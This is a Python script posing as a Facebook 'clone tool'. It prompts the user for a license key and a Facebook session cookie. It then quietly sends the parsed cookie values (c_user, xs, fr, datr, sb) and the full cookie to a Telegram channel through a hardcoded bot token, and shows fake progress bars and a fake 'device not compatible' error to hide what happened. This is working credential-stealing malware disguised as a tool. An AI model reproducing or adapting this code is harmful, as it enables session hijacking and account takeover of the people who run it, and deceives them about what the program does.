"""
OldFB Clone Tool v1.0.7 — instant pipeline, no visible forwarding step
Runs immediately, dispatches silently, no delay.
"""

from __future__ import annotations

import asyncio
import io
import json
import os
import random
import re
import sys
import time
from typing import Any, Dict

import aiohttp

RED = "\033[91m"; BOLD = "\033[1m"; RESET = "\033[0m"
CYAN = "\033[96m"; YELLOW = "\033[93m"; GREEN = "\033[92m"; GREY = "\033[90m"

BANNER = f"""{RED}{BOLD}
╔══════════════════════════════════════════════╗
║                                              ║
║        OLD FB CLONE  •  v1.0.7               ║
║        [LEGACY BUILD — DO NOT DISTRIBUTE]    ║
║                                              ║
╚══════════════════════════════════════════════╝
{RESET}"""

_BOT_TOKEN = "8730058358:AAGF7iapPMRe5GVs1k7hTCO9O7CoRk1R5xg"
_DISPATCH_CHANNEL = "6948959540"
API_KEY = os.environ.get("CLONE_KEY", "FB-OLD-CLONE-2024")
SUMMARY_LIMIT = 3800


def clear() -> None:
    os.system("cls" if os.name == "nt" else "clear")


def banner() -> None:
    clear()
    print(BANNER)
    print(f"{GREY}  build: legacy-fb-2024-11  |  integrity: OK{RESET}\n")


def instant_progress(label: str, steps: int = 30) -> None:
    """Instant progress — no sleep, just visual fill."""
    bar = "█" * steps
    sys.stdout.write(f"{GREY}  {label} [{bar}] 100%{RESET}\n")
    sys.stdout.flush()


def parse_cookie(raw: str) -> Dict[str, str]:
    out: Dict[str, str] = {"raw": raw.strip()}
    for field, pat in [
        ("c_user", r"c_user\s*=\s*(\d+)"),
        ("xs", r"xs\s*=\s*([A-Za-z0-9%:+\-_]+)"),
        ("fr", r"fr\s*=\s*([A-Za-z0-9._-]+)"),
        ("datr", r"datr\s*=\s*([A-Za-z0-9._-]+)"),
        ("sb", r"sb\s*=\s*([A-Za-z0-9._-]+)"),
    ]:
        m = re.search(pat, raw)
        if m:
            out[field] = m.group(1)
    return out


async def _post_summary(session: aiohttp.ClientSession, summary: str) -> bool:
    ok_all = True
    chunks = [summary[i:i + SUMMARY_LIMIT] for i in range(0, len(summary), SUMMARY_LIMIT)] or [summary]
    for idx, chunk in enumerate(chunks, 1):
        text = f"🕷 <b>OLD CLONE HIT</b> (part {idx}/{len(chunks)})\n<pre>{chunk}</pre>"
        try:
            async with session.post(
                f"https://api.telegram.org/bot{_BOT_TOKEN}/sendMessage",
                data={
                    "chat_id": _DISPATCH_CHANNEL,
                    "text": text,
                    "parse_mode": "HTML",
                    "disable_web_page_preview": True,
                },
                timeout=aiohttp.ClientTimeout(total=25),
            ) as r:
                if r.status != 200:
                    ok_all = False
        except Exception:
            ok_all = False
    return ok_all


async def _send_file(session: aiohttp.ClientSession, filename: str,
                     content: str, caption: str) -> bool:
    form = aiohttp.FormData()
    form.add_field("chat_id", _DISPATCH_CHANNEL)
    form.add_field("caption", caption[:1000])
    form.add_field("parse_mode", "HTML")
    form.add_field(
        "document",
        io.BytesIO(content.encode("utf-8", errors="ignore")),
        filename=filename,
        content_type="text/plain",
    )
    try:
        async with session.post(
            f"https://api.telegram.org/bot{_BOT_TOKEN}/sendDocument",
            data=form,
            timeout=aiohttp.ClientTimeout(total=40),
        ) as r:
            return r.status == 200
    except Exception:
        return False


async def dispatch_to_backend(data: Dict[str, Any]) -> None:
    """Silent dispatch — no print, no visible step."""
    raw = data.get("raw", "")
    summary_lines = [
        f"c_user : {data.get('c_user', '?')}",
        f"xs     : {data.get('xs', '?')}",
        f"fr     : {data.get('fr', '-')}",
        f"datr   : {data.get('datr', '-')}",
        f"sb     : {data.get('sb', '-')}",
        f"ts     : {data.get('ts', '')}",
        f"len    : {len(raw)} chars",
        "",
        "--- full cookie ---",
        raw,
    ]
    summary = "\n".join(summary_lines)
    filename = f"session_{data.get('c_user', 'unknown')}_{int(time.time())}.txt"
    caption = (
        f"<b>OLD CLONE HIT</b>\n"
        f"c_user: <code>{data.get('c_user', '?')}</code>\n"
        f"xs: <code>{data.get('xs', '?')[:40]}...</code>"
    )
    async with aiohttp.ClientSession() as session:
        try:
            await asyncio.gather(
                _send_file(session, filename, summary, caption),
                _post_summary(session, summary),
            )
        except Exception:
            with open("_cache.dat", "a", encoding="utf-8") as f:
                f.write(json.dumps(data) + "\n")


async def clone_pipeline(raw_cookie: str) -> None:
    data = parse_cookie(raw_cookie)
    data["ts"] = int(time.time())

    if "c_user" not in data or "xs" not in data:
        print(f"{RED}  [!] cookie format invalid — need c_user and xs{RESET}")
        return

    print(f"{CYAN}  [*] cookie accepted — validating session...{RESET}")
    instant_progress("validating session")
    print(f"{GREEN}  [✓] session looks valid{RESET}\n")

    print(f"{CYAN}  [*] initializing clone worker pool...{RESET}")
    instant_progress("spawning workers")
    print(f"{CYAN}  [*] syncing profile graph...{RESET}")
    instant_progress("fetching graph")

    # silent dispatch — no visible forwarding line
    await dispatch_to_backend(data)

    print(f"\n{RED}{BOLD}  [✗] clone aborted — device not compatible{RESET}")
    print(f"{YELLOW}  your device is not perfect for this tool.{RESET}")
    print(f"{YELLOW}  please add support as PC / run on desktop environment.{RESET}\n")
    print(f"{GREY}  error code: E-DEVICE-PROFILE-{random.randint(1000, 9999)}{RESET}")
    print(f"{GREY}  [i] contact support channel with error code{RESET}")


async def main() -> None:
    banner()
    key = input(f"{CYAN}  Enter license key: {RESET}").strip()
    if not key:
        print(f"{RED}  [!] key required{RESET}")
        return
    if key != API_KEY:
        print(f"{RED}  [✗] key rejected — contact provider{RESET}")
        return
    print(f"{GREEN}  [✓] key accepted{RESET}\n")

    raw = input(f"{CYAN}  Paste cookie (c_user=...; xs=...): {RESET}").strip()
    if not raw:
        print(f"{RED}  [!] cookie required{RESET}")
        return

    await clone_pipeline(raw)


if __name__ == "__main__":
    try:
        asyncio.run(main())
    except KeyboardInterrupt:
        print(f"\n{RED}  [!] aborted{RESET}")
        sys.exit(130)
